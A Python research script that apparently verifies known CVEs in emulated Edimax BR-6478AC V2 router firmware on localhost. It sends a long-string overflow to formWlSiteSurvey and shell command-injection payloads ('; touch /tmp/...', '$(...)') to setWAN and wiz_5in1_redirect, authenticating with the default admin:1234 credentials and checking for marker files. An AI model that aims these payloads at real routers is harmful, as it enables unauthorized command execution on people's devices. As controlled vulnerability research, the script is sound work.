#!/usr/bin/env python3
"""Controlled probes for Edimax BR-6478AC V2 known CVE functions.

Uses the same minimal adimax web runtime/adapter as the prior replay, but sends
the selector fields found in the static pseudocode so the vulnerable branch is
actually reached.  Records process logs and marker files per case.
"""
import base64
import json
import os
import socket
import subprocess
import time
import urllib.parse
from pathlib import Path

ROOTFS = "/home/vboxuser/edimax-run-rootfs"
ADAPTER = "/tmp/edimax-accepted-adapter.json"
REPO = "/home/vboxuser/mango-agent"
OUT = "/tmp/edimax-known-cve-probe.json"
AUTH = "Basic " + base64.b64encode(b"admin:1234").decode()


def q(payload):
    return urllib.parse.quote(payload, safe="")


CASES = []
# formWlSiteSurvey: static branch requires "done"; NVD parameter selSSID.
for n in (64, 256, 512, 1024, 2048):
    CASES.append({
        "name": f"formWlSiteSurvey_done_selSSID_{n}",
        "path": "/goform/formWlSiteSurvey",
        "body": f"done=1&selSSID={'A' * n}&selChan=1",
        "markers": [],
    })

# setWAN: wanMode 2/3/6 select PPPoE / PPTP / L2TP branches.
for mode, field, marker in (
    (2, "pppUserName", "edimax_setwan_ppp"),
    (3, "pptpUserName", "edimax_setwan_pptp"),
    (6, "L2TPUserName", "edimax_setwan_l2tp"),
):
    payload = f"x; touch /tmp/{marker}; #"
    CASES.append({
        "name": f"setWAN_wanMode{mode}_{field}_inject",
        "path": "/goform/setWAN",
        "body": f"wanMode={mode}&{field}={q(payload)}",
        "markers": [f"/home/vboxuser/edimax-run-rootfs/tmp/{marker}"],
    })

# wiz_5in1_redirect: static branch requires updateLogInPw_page.
for i, payload in enumerate((
    "x; touch /tmp/edimax_wiz_marker; #",
    "x$(touch /tmp/edimax_wiz_marker2)",
)):
    CASES.append({
        "name": f"wiz_5in1_redirect_updateLogInPw_page_newpass_inject_{i + 1}",
        "path": "/goform/wiz_5in1_redirect",
        "body": f"updateLogInPw_page=1&newpass={q(payload)}",
        "markers": [f"/home/vboxuser/edimax-run-rootfs/tmp/{m}" for m in (
            "edimax_wiz_marker", "edimax_wiz_marker2")],
    })


def sh(cmd, timeout=120):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)


def cleanup():
    sh("fuser -k 80/tcp 2>/dev/null || true")
    sh("umount -l " + ROOTFS + "/proc 2>/dev/null || true")
    sh("umount -l " + ROOTFS + "/sys 2>/dev/null || true")
    sh("rm -rf " + ROOTFS + ".snapshot")
    time.sleep(0.3)


def start_server():
    cleanup()
    result_path = "/tmp/edimax-probe-adapter-result.json"
    try:
        os.unlink(result_path)
    except OSError:
        pass
    before = set(Path("/tmp").glob("adapter-proc-*.log"))
    env = dict(os.environ)
    env["PYTHONPATH"] = REPO
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    proc = subprocess.run(
        ["python3", "-B", "-m", "mango.dynamic.adapter_executor",
         "--rootfs", ROOTFS, "--adapter", ADAPTER,
         "--allow-host-source", "/home/vboxuser/cross-fw/edimax/rootfs/dev/",
         "--snapshot", "--timeout", "30", "--result", result_path],
        capture_output=True, text=True, timeout=180, env=env)
    new_logs = sorted(set(Path("/tmp").glob("adapter-proc-*.log")) - before)
    try:
        result = json.loads(Path(result_path).read_text())
    except Exception:
        result = {}
    return result, new_logs, proc


def raw_request(path, body, timeout=8.0, method="POST"):
    data = f"{body}".encode()
    if method == "POST":
        req = (
            f"{method} {path} HTTP/1.0\r\n"
            f"Host: 127.0.0.1\r\n"
            f"Authorization: {AUTH}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(data)}\r\n"
            f"Connection: close\r\n\r\n"
        ).encode() + data
    else:
        req = (
            f"{method} {path} HTTP/1.0\r\n"
            f"Host: 127.0.0.1\r\n"
            f"Authorization: {AUTH}\r\n"
            f"Connection: close\r\n\r\n"
        ).encode()
    started = time.time()
    out = b""
    err = ""
    try:
        s = socket.create_connection(("127.0.0.1", 80), timeout=timeout)
        s.settimeout(timeout)
        s.sendall(req)
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
        s.close()
    except Exception as exc:  # noqa: BLE001
        err = f"{type(exc).__name__}: {exc}"
    return {
        "elapsed": round(time.time() - started, 2),
        "bytes": len(out),
        "first": out[:300].decode("latin-1", "replace"),
        "error": err,
    }


def main():
    results = []
    for case in CASES:
        server, logs, proc = start_server()
        item = {k: case[k] for k in ("name", "path", "body", "markers")}
        item["server_status"] = server.get("status")
        if server.get("status") != "accepted":
            item["error"] = "server not accepted"
            item["server_result"] = str(server)[:1000]
            results.append(item)
            cleanup()
            continue
        item["control"] = raw_request("/", b"", method="GET")
        item["response"] = raw_request(case["path"], case["body"])
        time.sleep(1.0)
        item["health_after"] = raw_request("/", b"", method="GET")
        item["markers_present"] = {m: os.path.exists(m) for m in case["markers"]}
        log_texts = []
        for p in logs:
            try:
                log_texts.append(p.read_text(errors="replace")[-3000:])
            except OSError:
                pass
        item["process_logs"] = "\n---\n".join(log_texts)[-4000:]
        results.append(item)
        Path(OUT).write_text(json.dumps(results, ensure_ascii=False, indent=2), encoding="utf-8")
        print(json.dumps(item, ensure_ascii=False), flush=True)
        cleanup()
    Path(OUT).write_text(json.dumps(results, ensure_ascii=False, indent=2), encoding="utf-8")
    print("SUMMARY\n" + json.dumps(results, ensure_ascii=False, indent=2))


if __name__ == "__main__":
    main()
